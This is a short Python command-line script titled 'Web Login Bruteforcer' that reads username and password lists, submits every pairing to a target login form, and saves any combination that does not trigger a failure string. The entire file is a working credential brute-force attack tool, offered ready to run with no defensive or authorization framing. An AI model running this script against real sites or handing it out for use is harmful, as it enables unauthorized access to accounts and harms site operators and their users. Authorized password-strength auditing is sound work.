import requests
import argparse

# CLI arguments
parser = argparse.ArgumentParser(description="Web Login Bruteforcer")
parser.add_argument("--url", required=True, help="Target login URL")
parser.add_argument("--userlist", required=True, help="File with usernames")
parser.add_argument("--passlist", required=True, help="File with passwords")
parser.add_argument("--userfield", default="username", help="Username field name")
parser.add_argument("--passfield", default="password", help="Password field name")
parser.add_argument("--fail-string", default="Invalid", help="String that indicates login failure")
parser.add_argument("--outfile", default="valid.txt", help="Output file for valid credentials")
args = parser.parse_args()

def bruteforce():
    # reading logins and passwords from files
    with open(args.userlist, "r") as uf, open(args.passlist, "r") as pf:
        users = [u.strip() for u in uf]
        passwords = [p.strip() for p in pf]

    # iterating through all combinations
    for user in users:
        for pwd in passwords:
            data = {args.userfield: user, args.passfield: pwd}

            try:
                # send a POST request to the login form
                r = requests.post(args.url, data=data, timeout=5)
            except requests.RequestException as e:
                print(f"[!] Connection error: {e}")
                continue

            # check if the response contains a line indicating a failure
            if args.fail_string not in r.text:
                print(f"[+] Valid credentials found: {user}:{pwd}")
                
                with open(args.outfile, "a") as out:
                    out.write(f"{user}:{pwd}\n")
                return  # ends after finding the first successful pair
            else:
                print(f"[-] Failed: {user}:{pwd}")

if __name__ == "__main__":
    bruteforce()
